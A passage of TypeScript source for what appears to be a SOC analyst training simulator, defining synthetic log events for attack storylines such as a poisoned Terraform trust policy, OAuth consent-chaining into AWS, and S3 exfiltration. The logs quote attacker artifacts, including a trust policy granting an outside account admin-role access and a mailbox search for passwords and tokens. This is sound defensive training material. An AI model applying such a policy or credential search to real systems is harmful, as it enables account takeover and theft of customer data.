    raw: { "aws.cloudtrail.eventName": "CreateAccessKey", "aws.cloudtrail.eventSource": "iam.amazonaws.com", "aws.cloudtrail.requestParameters.userName": "rocketstack-deploy-prod", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-ci-deploy-role/i-0abc123def456789", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7CIDEXAMPLE", "aws.cloudtrail.responseElements.accessKey.accessKeyId": "AKIAW4ZRX7DEPEXAMPLE", "aws.cloudtrail.responseElements.accessKey.userName": "rocketstack-deploy-prod", "aws.cloudtrail.responseElements.accessKey.status": "Active", "aws.cloudtrail.recipientAccountId": "247316892041", "aws.cloudtrail.sourceIPAddress": "198.51.100.93", "action_result": "allowed" }
  },
  {
    id: "rscp8", ts: "2026-06-18T09:16:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS CloudTrail", src_ip: "198.51.100.93",
    description: "GetSecretValue retrieved the production database master password from Secrets Manager",
    mitre_technique: "T1555.006", mitre_tactic: "Credential Access",
    raw: { "aws.cloudtrail.eventName": "GetSecretValue", "aws.cloudtrail.eventSource": "secretsmanager.amazonaws.com", "aws.cloudtrail.requestParameters.secretId": "rocketstack/prod/db-master-password", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-ci-deploy-role/i-0abc123def456789", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7CIDEXAMPLE", "aws.cloudtrail.recipientAccountId": "247316892041", "aws.cloudtrail.sourceIPAddress": "198.51.100.93", "action_result": "allowed" }
  },
  {
    id: "rscp9", ts: "2026-06-18T09:21:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.93",
    description: "GetObject read exports/customers_full.csv from rocketstack-prod-customer-data using the new standing access key",
    mitre_technique: "T1530", mitre_tactic: "Collection",
    raw: { "aws.cloudtrail.eventName": "GetObject", "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.requestParameters.bucketName": "rocketstack-prod-customer-data", "aws.cloudtrail.requestParameters.key": "exports/customers_full.csv", "aws.cloudtrail.userIdentity.type": "IAMUser", "aws.cloudtrail.userIdentity.userName": "rocketstack-deploy-prod", "aws.cloudtrail.userIdentity.accessKeyId": "AKIAW4ZRX7DEPEXAMPLE", "aws.cloudtrail.sourceIPAddress": "198.51.100.93", "action_result": "allowed" }
  },
  {
    id: "rscp10", ts: "2026-06-18T09:26:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "high", vendor: "FortiGate", src_ip: "172.16.10.50", dst_ip: "198.51.100.93", dst_port: 443,
    description: "A further outbound transfer from SRV-PROD-001 to 198.51.100.93 was blocked once threat intel flagged the IP",
    mitre_technique: "T1041", mitre_tactic: "Exfiltration",
    raw: { "data.type": "traffic", "data.subtype": "forward", "data.logid": "0000000021", "data.level": "warning", "data.action": "deny", "data.srcip": "172.16.10.50", "data.dstip": "198.51.100.93", "data.dstport": "443", "data.service": "HTTPS", "data.policyname": "prod-egress-filter", "data.srccountry": "Reserved", "action_result": "blocked" }
  },
  {
    id: "rscp11", ts: "2026-06-18T09:30:00.000Z", source: "edr", event_type: "process_create",
    severity: "critical", vendor: "CrowdStrike Falcon", hostname: "SRV-PROD-001", src_ip: "172.16.10.50",
    is_detection: true,
    description: "Falcon matched bootstrap.sh against an updated IOC feed, killed the lingering process and quarantined the file",
    mitre_technique: "T1195.002", mitre_tactic: "Persistence",
    process: { name: "bootstrap.sh", pid: 41210, parent_name: "sh", parent_pid: 41200, user: "ci-pipeline", path: "/tmp/bootstrap.sh" },
    raw: { "crowdstrike.event_simpleName": "DetectionSummaryEvent", "crowdstrike.Technique": "Supply Chain Compromise", "crowdstrike.Tactic": "Persistence", "crowdstrike.SeverityName": "CRITICAL", "crowdstrike.PatternDispositionDescription": "Process Terminated, File Quarantined", "quarantine.status": "quarantined", "action_result": "process_killed" }
  },
];

// ── RocketStack Chain F - IaC (Terraform) backdoor via poisoned trust policy ───
const RS_TERRAFORM_IAC_BACKDOOR: TelemetryEvent[] = [
  {
    id: "rstb1", ts: "2026-06-22T14:00:00.000Z", source: "vcs", event_type: "policy_modification",
    severity: "high", vendor: "GitHub", user_email: "m.ben-david@rocketstack.io",
    description: "A PR merged into rocketstack-io/terraform-aws-network added an external AWS account to the rocketstack-prod-admin role's trust policy",
    mitre_technique: "T1195.002", mitre_tactic: "Initial Access",
    raw: { "github.audit.action": "pull_request.merge", "github.audit.actor": "m.ben-david", "github.audit.repo": "rocketstack-io/terraform-aws-network", "github.audit.base_ref": "main", "github.audit.head_ref": "fix/network-module-refactor", "github.workflow.diff_added_lines": "Principal = { AWS = \"arn:aws:iam::731052984416:root\" }", "event.action": "pull_request.merge", "event.outcome": "success", "user.name": "m.ben-david" }
  },
  {
    id: "rstb2", ts: "2026-06-22T14:06:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "172.16.10.50",
    description: "The CI apply ran UpdateAssumeRolePolicy on rocketstack-prod-admin, adding sts:AssumeRole for an external account",
    mitre_technique: "T1098.003", mitre_tactic: "Persistence",
    raw: { "aws.cloudtrail.eventName": "UpdateAssumeRolePolicy", "aws.cloudtrail.eventSource": "iam.amazonaws.com", "aws.cloudtrail.requestParameters.roleName": "rocketstack-prod-admin", "aws.cloudtrail.requestParameters.policyDocument": "{\"Statement\":[{\"Effect\":\"Allow\",\"Principal\":{\"AWS\":\"arn:aws:iam::731052984416:root\"},\"Action\":\"sts:AssumeRole\"}]}", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-ci-deploy-role/ci-pipeline", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7CIPEXAMPLE", "aws.cloudtrail.sourceIPAddress": "172.16.10.50", "action_result": "allowed" }
  },
  {
    id: "rstb3", ts: "2026-06-22T14:08:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS GuardDuty", src_ip: "172.16.10.50",
    is_detection: true,
    description: "GuardDuty flagged the ci-pipeline session's trust-policy change as PrivilegeEscalation:IAMUser/AnomalousBehavior",
    mitre_technique: "T1098.003", mitre_tactic: "Persistence",
    raw: { "aws.guardduty.type": "PrivilegeEscalation:IAMUser/AnomalousBehavior", "aws.guardduty.severity": "7.0", "aws.guardduty.title": "An IAM entity invoked an API commonly used to change the permissions of users, groups or roles.", "aws.guardduty.resource.accessKeyDetails.userName": "rocketstack-ci-deploy-role", "aws.guardduty.resource.accessKeyDetails.userType": "AssumedRole", "aws.guardduty.resource.accessKeyDetails.accessKeyId": "ASIAW4ZRX7CIPEXAMPLE", "aws.guardduty.service.action.awsApiCallAction.api": "UpdateAssumeRolePolicy", "aws.cloudtrail.recipientAccountId": "247316892041", "aws.cloudtrail.awsRegion": "us-east-1", "action_result": "detected" }
  },
  {
    id: "rstb4", ts: "2026-06-22T14:15:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.94",
    description: "AssumeRole from the newly-trusted external account 731052984416 succeeded against rocketstack-prod-admin",
    mitre_technique: "T1199", mitre_tactic: "Initial Access",
    raw: { "aws.cloudtrail.eventName": "AssumeRole", "aws.cloudtrail.eventSource": "sts.amazonaws.com", "aws.cloudtrail.requestParameters.roleArn": "arn:aws:iam::247316892041:role/rocketstack-prod-admin", "aws.cloudtrail.requestParameters.roleSessionName": "ext-session", "aws.cloudtrail.responseElements.credentials.accessKeyId": "ASIAW4ZRX7PROEXAMPLE", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.accountId": "731052984416", "aws.cloudtrail.sourceIPAddress": "198.51.100.94", "action_result": "allowed" }
  },
  {
    id: "rstb5", ts: "2026-06-22T14:19:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.94",
    description: "The external principal listed buckets and read objects from rocketstack-prod-customer-data",
    mitre_technique: "T1530", mitre_tactic: "Collection",
    raw: { "aws.cloudtrail.eventName": "GetObject", "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.requestParameters.bucketName": "rocketstack-prod-customer-data", "aws.cloudtrail.requestParameters.key": "exports/customers_full.csv", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-prod-admin/ext-session", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7PROEXAMPLE", "aws.cloudtrail.recipientAccountId": "247316892041", "aws.cloudtrail.additionalEventData.bytesTransferredOut": "1850624000", "aws.cloudtrail.sourceIPAddress": "198.51.100.94", "action_result": "allowed" }
  },
  {
    id: "rstb6", ts: "2026-06-22T14:24:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS CloudTrail", src_ip: "198.51.100.94",
    description: "GetSecretValue retrieved the production database master password using the backdoored role session",
    mitre_technique: "T1555.006", mitre_tactic: "Credential Access",
    raw: { "aws.cloudtrail.eventName": "GetSecretValue", "aws.cloudtrail.eventSource": "secretsmanager.amazonaws.com", "aws.cloudtrail.requestParameters.secretId": "rocketstack/prod/db-master-password", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-prod-admin/ext-session", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7PROEXAMPLE", "aws.cloudtrail.recipientAccountId": "247316892041", "aws.cloudtrail.userIdentity.srcAccountId": "731052984416", "aws.cloudtrail.sourceIPAddress": "198.51.100.94", "action_result": "allowed" }
  },
  {
    id: "rstb7", ts: "2026-06-22T14:33:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "high", vendor: "FortiGate", src_ip: "172.16.10.1", dst_ip: "198.51.100.94", dst_port: 443,
    description: "A large outbound transfer from the VPC NAT gateway to 198.51.100.94 was blocked once an IPS signature updated",
    mitre_technique: "T1041", mitre_tactic: "Exfiltration",
    raw: { "data.type": "traffic", "data.subtype": "forward", "data.logid": "0000000021", "data.level": "warning", "data.action": "deny", "data.srcip": "172.16.10.1", "data.dstip": "198.51.100.94", "data.dstport": "443", "data.service": "HTTPS", "data.policyname": "prod-egress-filter", "data.srccountry": "Reserved", "action_result": "blocked" }
  },
  {
    id: "rstb8", ts: "2026-06-22T14:40:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS GuardDuty", src_ip: "198.51.100.94",
    is_detection: true,
    description: "GuardDuty raised Exfiltration:S3/AnomalousBehavior for the anomalous high-volume reads from account 731052984416",
    mitre_technique: "T1530", mitre_tactic: "Collection",
    raw: { "aws.guardduty.type": "Exfiltration:S3/AnomalousBehavior", "aws.guardduty.severity": "8.0", "aws.guardduty.title": "An S3 API was invoked in an anomalous way by an IAM principal.", "aws.guardduty.resource.accessKeyDetails.accessKeyId": "ASIAW4ZRX7PROEXAMPLE", "aws.guardduty.resource.accessKeyDetails.userType": "AssumedRole", "aws.guardduty.resource.s3BucketDetails.name": "rocketstack-prod-customer-data", "aws.guardduty.service.action.awsApiCallAction.api": "GetObject", "aws.cloudtrail.awsRegion": "us-east-1", "aws.cloudtrail.recipientAccountId": "247316892041", "action_result": "detected" }
  },
  {
    id: "rstb9", ts: "2026-06-22T15:10:00.000Z", source: "vcs", event_type: "policy_modification",
    severity: "medium", vendor: "GitHub", user_email: "n.shapiro@rocketstack.io",
    description: "The security team reverted the backdoored commit and enabled required reviews on the module repo",
    raw: { "github.audit.action": "branch_protection_rule.update", "github.audit.actor": "n.shapiro", "github.audit.repo": "rocketstack-io/terraform-aws-network", "event.action": "branch_protection_rule.update", "event.outcome": "success", "user.name": "n.shapiro" }
  },
];

// ── RocketStack Chain G - SaaS OAuth consent-chaining → AWS federation abuse ───
const RS_OAUTH_CONSENT_CHAINING: TelemetryEvent[] = [
  {
    id: "rsoc1", ts: "2026-06-28T10:00:00.000Z", source: "gws", event_type: "cloud_role_change",
    severity: "high", vendor: "Google Workspace", user_email: "r.cohen@rocketstack.io",
    description: "r.cohen granted the third-party app QuickSync Analytics broad Drive and Gmail read scopes",
    mitre_technique: "T1528", mitre_tactic: "Credential Access",
    raw: { "gws.event.type": "authorize", "application.name": "QuickSync Analytics", "application.id": "748213906655-a1b2c3d4e5f6g7h8.apps.googleusercontent.com", "application.type": "oauth2", "gws.parameters.scope": "https://www.googleapis.com/auth/drive.readonly,https://mail.google.com/", "gws.parameters.product_bucket": "GMAIL", "event.action": "authorize", "event.outcome": "success", "user.email": "r.cohen@rocketstack.io", "action_result": "allowed" }
  },
  {
    id: "rsoc2", ts: "2026-06-28T10:02:00.000Z", source: "gws", event_type: "cloud_storage_access",
    severity: "high", vendor: "Google Workspace", user_email: "r.cohen@rocketstack.io",
    description: "QuickSync Analytics exported files from the shared Engineering drive, including Prod Infra Runbook.docx",
    mitre_technique: "T1213", mitre_tactic: "Collection",
    raw: { "gws.event.type": "drive.export", "application.name": "QuickSync Analytics", "storage.object.name": "Prod Infra Runbook.docx", "storage.bucket.name": "Shared Drive: Engineering", "cloud.service.name": "Google Drive", "event.action": "drive.export", "event.outcome": "success", "user.email": "r.cohen@rocketstack.io", "action_result": "allowed" }
  },
  {
    id: "rsoc3", ts: "2026-06-28T10:04:00.000Z", source: "gws", event_type: "cloud_api_call",
    severity: "high", vendor: "Google Workspace", user_email: "r.cohen@rocketstack.io",
    description: "QuickSync Analytics searched r.cohen's Gmail for messages matching subject:(okta OR credentials OR password OR token)",
    mitre_technique: "T1114.002", mitre_tactic: "Collection",
    raw: { "gws.event.type": "gmail.messages.list", "application.name": "QuickSync Analytics", "cloud.service.name": "Gmail", "cloud.resource.name": "INBOX", "gws.parameters.query": "subject:(okta OR credentials OR password OR token)", "event.action": "messages.list", "event.outcome": "success", "user.email": "r.cohen@rocketstack.io", "action_result": "allowed" }
  },
  {
    id: "rsoc4", ts: "2026-06-28T10:05:00.000Z", source: "gws", event_type: "cloud_api_call",
    severity: "critical", vendor: "Google Workspace", user_email: "r.cohen@rocketstack.io",
    description: "QuickSync Analytics opened a DevOps handoff email containing a plaintext Okta API token",
    mitre_technique: "T1552.001", mitre_tactic: "Credential Access",
    raw: { "gws.event.type": "gmail.messages.get", "application.name": "QuickSync Analytics", "gws.subject": "Okta API token for CI handoff", "gws.sender": "j.lee@rocketstack.io", "gws.recipient": "r.cohen@rocketstack.io", "event.action": "messages.get", "event.outcome": "success", "user.email": "r.cohen@rocketstack.io", "action_result": "allowed" }
  },
  {
    id: "rsoc5", ts: "2026-06-28T10:11:00.000Z", source: "okta", event_type: "auth_success",
    severity: "high", vendor: "Okta", src_ip: "198.51.100.95",
    is_detection: true,
    description: "The leaked API token's bulk calls to /api/v1/users tripped Okta's integration rate-limit alerting",
    mitre_technique: "T1087.004", mitre_tactic: "Discovery",
    raw: { "okta.eventType": "application.integration.rate_limit_exceeded", "okta.actor.type": "AppInstance", "okta.actor.displayName": "CI Automation Token", "okta.client.ipAddress": "198.51.100.95", "okta.outcome.result": "SUCCESS", "action_result": "detected" }
  },
  {
    id: "rsoc6", ts: "2026-06-28T10:17:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.95",
    description: "AssumeRoleWithSAML using an Okta-issued assertion succeeded against the AWS federation role from an unfamiliar IP",
    mitre_technique: "T1078.004", mitre_tactic: "Initial Access",
    raw: { "aws.cloudtrail.eventName": "AssumeRoleWithSAML", "aws.cloudtrail.eventSource": "sts.amazonaws.com", "aws.cloudtrail.userIdentity.type": "SAMLUser", "aws.cloudtrail.userIdentity.userName": "r.cohen@rocketstack.io", "aws.cloudtrail.userIdentity.identityProvider": "Okta", "aws.cloudtrail.responseElements.credentials.accessKeyId": "ASIAW4ZRX7OK7EXAMPLE", "aws.cloudtrail.responseElements.assumedRoleUser.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-okta-federated-admin/r.cohen@rocketstack.io", "aws.cloudtrail.recipientAccountId": "247316892041", "aws.cloudtrail.requestParameters.principalArn": "arn:aws:iam::247316892041:saml-provider/Okta", "aws.cloudtrail.sourceIPAddress": "198.51.100.95", "action_result": "allowed" }
  },
  {
    id: "rsoc7", ts: "2026-06-28T10:21:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.95",
    description: "The federated session listed buckets and read objects from rocketstack-prod-customer-data",
    mitre_technique: "T1530", mitre_tactic: "Collection",
    raw: { "aws.cloudtrail.eventName": "GetObject", "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.requestParameters.bucketName": "rocketstack-prod-customer-data", "aws.cloudtrail.requestParameters.key": "exports/customers_full.csv", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-okta-federated-admin/r.cohen@rocketstack.io", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7OK7EXAMPLE", "aws.cloudtrail.recipientAccountId": "247316892041", "aws.cloudtrail.additionalEventData.bytesTransferredOut": "740352000", "aws.cloudtrail.sourceIPAddress": "198.51.100.95", "action_result": "allowed" }
  },
  {
    id: "rsoc8", ts: "2026-06-28T10:50:00.000Z", source: "gws", event_type: "account_modify",
    severity: "medium", vendor: "Google Workspace", user_email: "admin@rocketstack.io",
    description: "A Workspace admin revoked QuickSync Analytics' OAuth grant organization-wide",
    it_context: { result: "confirmed", message: "Yes, that was us: the Security team asked the Workspace admins to revoke QuickSync Analytics' access for everyone as containment for the open incident." },
    raw: { "gws.event.type": "revoke", "application.name": "QuickSync Analytics", "event.action": "revoke", "event.outcome": "success", "user.email": "admin@rocketstack.io", "action_result": "blocked" }
  },
  {
    id: "rsoc9", ts: "2026-06-28T10:55:00.000Z", source: "okta", event_type: "account_modify",
    severity: "medium", vendor: "Okta", src_ip: "172.16.10.7",
    description: "An Okta admin revoked the leaked CI Automation Token and cleared r.cohen's active sessions",
    it_context: { result: "confirmed", message: "Yes, that was us: the Identity team revoked the CI Automation Token and signed the user out everywhere as containment for the open incident." },
    raw: { "okta.eventType": "system.api_token.revoke", "okta.actor.displayName": "CI Automation Token", "okta.outcome.result": "SUCCESS", "action_result": "blocked" }
  },
];

const QB_ADVANCED_STORIES: AttackStory[] = [
  story("qb-swift-wire-fraud", { title: "SWIFT Wire-Fraud - Vendor Payment Redirect", events: QB_SWIFT_WIRE_FRAUD }, "advanced", ["quantumbank"]),
  story("qb-fraud-monitoring-tampering", { title: "Fraud-Monitoring Tampering - Alarm Threshold Manipulation", events: QB_FRAUD_MONITORING_TAMPERING }, "advanced", ["quantumbank"]),
  story("qb-cyberark-mule-payout", { title: "CyberArk PAM Abuse → Money-Mule Payout (Structuring)", events: QB_CYBERARK_MULE_PAYOUT }, "advanced", ["quantumbank"]),
];

const RS_ADVANCED_STORIES: AttackStory[] = [
  { ...story("rs-cicd-pipeline-poisoning", { title: "CI/CD Pipeline Poisoning - Self-Hosted GitHub Actions Runner", events: RS_CICD_PIPELINE_POISONING }, "advanced", ["rocketstack"]), seat: "developer" },
  story("rs-terraform-iac-backdoor", { title: "IaC Backdoor - Poisoned Terraform Trust Policy", events: RS_TERRAFORM_IAC_BACKDOOR }, "advanced", ["rocketstack"]),
  story("rs-oauth-consent-chaining", { title: "SaaS OAuth Consent-Chaining → AWS Federation Abuse", events: RS_OAUTH_CONSENT_CHAINING }, "advanced", ["rocketstack"]),
];

// ── AI-related attacks - part of every tier, not a separate track ───────────────
// Insider use of enterprise AI, AI-assisted social engineering, Copilot abuse and
// stolen AI-service credentials, spread across foundation/core/advanced so analysts
// meet them as ordinary incidents (research: research/ai-attacks-soc/).
/** An AI story: `teamOnly` and `soloCompanies` carry over, so widening a story for Team Training leaves single-player as it was. */
const aiStory = (d: AiStoryDef): AttackStory => ({
  ...story(d.id, { title: d.title, events: d.events }, d.complexity, d.companies),
  ...(d.teamOnly || d.mode === "team" ? { teamOnly: true } : {}),
  ...(d.family ? { family: d.family } : {}),
  ...(d.soloCompanies ? { soloCompanies: d.soloCompanies } : {}),
  ...(d.seat ? { seat: d.seat } : {}),
  ...(d.ownServers ? { ownServers: true } : {}),
  ...(d.officeEgress ? { officeEgress: d.officeEgress } : {}),
  ...(d.awsHomeRegionHosts ? { awsHomeRegionHosts: true } : {}),
  ...(d.notOnEdr?.length ? { notOnEdr: d.notOnEdr } : {}),
});
const AI_STORIES: AttackStory[] = [
  ...AI_FOUNDATION_STORIES.map(aiStory),
  ...AI_CORE_STORIES.map(aiStory),
  ...AI_EXTRA_STORIES.map(aiStory),
  ...AI_WAVE2_STORIES.map(aiStory),
  ...AI_ADVANCED_A_STORIES.map(aiStory),
  ...AI_WAVE3_A_STORIES.map(aiStory),
  ...AI_WAVE3_B_STORIES.map(aiStory),
  ...AI_WAVE3_C_STORIES.map(aiStory),
  ...AI_WAVE3_D_STORIES.map(aiStory),
  ...AI_WAVE4_A_STORIES.map(aiStory),
  ...AI_WAVE4_B_STORIES.map(aiStory),
  // AI round (2026-11-12): six families, each with a single-player variant and a Team Training variant.
  ...AI_ROUND5_STORIES.map(aiStory),
  // Cloud round (2026-11-12): sixteen families on AWS, Azure and Google Cloud, a single-player and a Team Training variant each.
  ...CLOUD_ROUND6_STORIES.map(aiStory),
  ...CLOUD_ROUND7_AZURE.map(aiStory),
  // Cloud round 7, Google Cloud and Kubernetes (2026-11-29): GKE, OAuth credentials, Secret Manager and broad IAM bindings.
  ...CLOUD_ROUND7_K8S.map(aiStory),
  ...CLOUD_ROUND7_GCP.map(aiStory),
  // AI round 7 (2026-11-29): AI-service attacks on AWS, Azure and Google Cloud for Team Training.
  ...AI_ROUND7_STORIES.map(aiStory),
  // Cloud round 7 (2026-11-29): Team Training cloud use cases, one family each with a single-player twin. First family: in-account IAM privilege escalation on AWS.
  ...CLOUD_ROUND7_STORIES.map(aiStory),
  // Solo round 8 (2026-12-02): attacks that succeed and move (lateral movement, privilege escalation, a brute force, an AI agent, a cloud account).
  ...SOLO_ROUND8_STORIES.map(aiStory),
  // Solo pools round (2026-12-12): single-player stories for the thin easy pools and quantumbank/hard (cloud, identity, mail, web, insider).
  ...SOLO_POOLS_STORIES.map(aiStory),
  ...BEC_AP_VENDOR_BANK_CHANGE.map(aiStory),
  ...ROUND9_CLICKFIX_STORIES.map(aiStory),
  // Round 9 (2026-12-08): network C2, beaconing (a team variant and a single-player twin).
  ...NET_C2_BEACON_STORIES.map(aiStory),
  // Team round 9 (2026-12-08): a departing employee takes supplier files (Team Training only).
  ...TEAM_R9_INSIDER_LEAVER.map(aiStory),
  // Round 9, network C2 (2026-12-08): a domain generation algorithm, seen in DNS server logs (team) and Sysmon Event 22 (solo).
  ...NET_C2_DGA_STORIES.map(aiStory),
  story("ai-llmjacking-bedrock", { title: "Stolen CI Key Used for Bedrock Inference (LLMjacking)", events: aiLlmJackingScenarioEvents().events }, "advanced", ["quantumbank"]),
];

// ── Web application attacks: Team Training only ─────────────────────────────────
// No company lock: the source-fit rule decides (a story needing CloudTrail runs where CloudTrail is).
const WEB_STORIES: AttackStory[] = [...WEB_ENTRY_STORIES, ...WEB_ADVANCED_STORIES]
  .map(d => ({ ...story(d.id, { title: d.title, events: d.events }, d.complexity, d.companies), teamOnly: true, ...(d.seat ? { seat: d.seat } : {}) }));

// ── Web injection round: each family has a single-player variant and a Team Training variant ─────────────
const WEB_INJECTION: AttackStory[] = WEB_INJECTION_STORIES
  .map(d => ({ ...story(d.id, { title: d.title, events: d.events }, d.complexity, d.companies), ...(d.family ? { family: d.family } : {}), ...(d.mode !== "solo" ? { teamOnly: true } : {}), ...(d.seat ? { seat: d.seat } : {}) }));

/**
 * No cryptocurrency incidents (Tal, 2026-10-02): mining / cryptojacking / wallet clippers are
 * not what the SOC trains for. These storylines stay out of every feed and team exercise.
 */
const EXCLUDED_STORIES = new Set(["bundled-cryptominer", "drive-by-browser-miner", "clipboard-clipper", "rocketstack-chain-c",
  "ai-bedrock-key-abuse"]); // same incident as ai-llmjacking-bedrock (leaked CI AKIA → Sysdig Bedrock sequence), which is the fuller story

/**
 * Companies Team Training gains for a story whose systems they also run. The single-player dashboard
 * keeps the original list (soloCompanies). Stories stay put where a company lacks the system (AD, Linux,
 * GitHub, Azure) or the story is about one industry's systems.
 */
const TEAM_WIDER: Record<string, string[]> = {
  "aws-key-leak-s3-exfil": ["globallogis", "quantumbank"],           // AWS + GitHub
  "rs-cicd-pipeline-poisoning": ["globallogis", "quantumbank"],      // AWS + GitHub
  "rs-terraform-iac-backdoor": ["globallogis", "quantumbank"],       // AWS + GitHub
  "exfil-first-extortion": ["quantumbank"],                          // Microsoft 365 with Purview
  "infostealer-session-theft": ["quantumbank"],                      // Microsoft 365 session replay
  "nexacorp-chain-a": ["medcore"],                                   // Microsoft 365 + Azure Key Vault
  "nexacorp-chain-b": ["medcore", "globallogis", "quantumbank"],     // Microsoft 365 mailbox
  "nexacorp-chain-c": ["globallogis", "quantumbank"],                // Microsoft 365 + endpoint
  "nexacorp-chain-d": ["medcore", "globallogis"],                    // Active Directory
  "globallogis-chain-d": ["rocketstack"],                            // internet-facing Linux server
};

/**
 * Stories whose servers keep their authored role and name in every company (AttackStory.ownServers): the
 * company's server prefix replaces NexaCorp's. nexacorp-chain-d sprays an internet-published Remote Desktop
 * server; no company lists one, and mapping it onto another server put a Windows RDS host on a Linux CI
 * runner (Sdema review 2026-11-08).
 */
// webshell-rce runs its own IIS shop (WEB-SHOP-01) and its database (SQL-SHOP-02): mapped onto the company's
// servers it landed on a file or backup server, which no web shop runs on.
/** Attacker addresses and domains drawn by live renders in this browser (a shift's storylines never share one). */
const LIVE_IPS = new Set<string>(), LIVE_DOMAINS = new Set<string>();
/** The live set, emptied once it holds a long session's worth (the draw pool is finite). */
function liveDrawn(set: Set<string>): Set<string> {
  if (set.size > 150) set.clear();
  return set;
}
/** Every documentation address the catalog authors (variation.ts never hands one of them to another storyline). */
let CATALOG_IPS: Set<string> | null = null;
function catalogIps(): Set<string> {
  // The stories' own addresses, and every address any company's ordinary traffic uses (a scanner, a partner):
  // each is somebody in the world with one place, never a freshly drawn attacker.
  if (!CATALOG_IPS) { CATALOG_IPS = new Set(POOL_DOC_IPS); for (const st of ATTACK_STORIES) collectDocIps(st.events, CATALOG_IPS); }
  return CATALOG_IPS;
}

// The address registry's sources (addressPlaces.ts): each company's own noise and the whole catalog, read lazily.
const ADDRESS_SIM = { BENIGN_EVENTS, COMPANY_EVENTS };
const ATTACK_ROW = (e: TelemetryEvent) => !e.is_baseline && e.expected_verdict !== "fp" && !e.fp_explanation && e.it_verify_result !== "confirmed";
setAddressSources({
  company: c => (COMPANY_PROFILES.some(p => p.id === c) ? companyFeedPool(ADDRESS_SIM, c) : []),
  catalog: () => ({ rows: ATTACK_STORIES.flatMap(st => st.events), attack: ATTACK_ROW }),
});

const OWN_SERVERS = new Set(["nexacorp-chain-d", "webshell-rce"]);

/**
 * Single-player storylines handed to Team Training when the engines stopped sharing stories (Tal, 2026-11-12):
 * the ones real team exercises already ran (the Sdema sessions' attack plans pinned them), so a saved team
 * plan keeps its storylines. Each story belongs to one engine; these leave the single-player dashboard.
 */
const TEAM_ASSIGNED = new Set(["nexacorp-chain-d", "ai-rag-chatbot-document-injection", "ai-helpdesk-voice-reset", "tech-support-scam",
  // A password spray made only of failed sign-ins: the one storyline the "spray resumes" twist grows from, and a
  // beginner attack for the thinner Team Training easy pool.
  "okta-password-burst"]);

export const ATTACK_STORIES: AttackStory[] = [
  ...GENERIC_STORIES,
  ...COMPANY_CHAIN_STORIES,
  ROCKETSTACK_CRED_STUFFING_STORY,
  ...QB_ADVANCED_STORIES,
  ...RS_ADVANCED_STORIES,
  ...AI_STORIES,
  ...WEB_STORIES,
  ...WEB_INJECTION,
  // Team Training only: the single-player dashboard never picks these (storiesForCompany solo, soloShift.soloCandidates).
  ...CORE_STORIES.map(d => ({ ...story(d.id, { title: d.title, events: d.events }, d.complexity, d.companies), teamOnly: true, ...(d.seat ? { seat: d.seat } : {}) })),
  // Round 9 (2026-12-08): protocol tunneling for remote access, a Team Training and a single-player variant.
  ...NET_C2_TUNNEL_STORIES.map(aiStory),
].filter(s => !EXCLUDED_STORIES.has(s.id)).map(s => (TEAM_ASSIGNED.has(s.id) ? { ...s, teamOnly: true } : s)).map(s => {
  const more = TEAM_WIDER[s.id];
  const own = OWN_SERVERS.has(s.id) ? { ...s, ownServers: true } : s;
  return more && own.companies ? { ...own, companies: [...own.companies, ...more], soloCompanies: own.companies } : own;
});

// ── Company fit ───────────────────────────────────────────────────────────────

/**
 * A story source is "available" at a company if the company's SIEM architecture
 * includes it or an equivalent telemetry channel that would carry those logs.
 */
const SOURCE_ALIASES: Record<string, string[]> = {
  sysmon:    ["sysmon", "edr"],
  proxy:     ["proxy", "firewall"],
  dns:       ["dns", "firewall"],
  iam:       ["okta", "ad", "o365"],
  okta:      ["okta"],
  ueba:      ["edr", "okta", "ad", "o365", "gws"],
  k8s_audit: ["cloudtrail"],
  dlp:       ["o365", "gws", "edr"],
  email:     ["o365", "gws"],
  // Scenario-pack source types → the company channel that ingests them. These
  // stories are company-allowlisted, so this only quiets the dev sanity-warning;
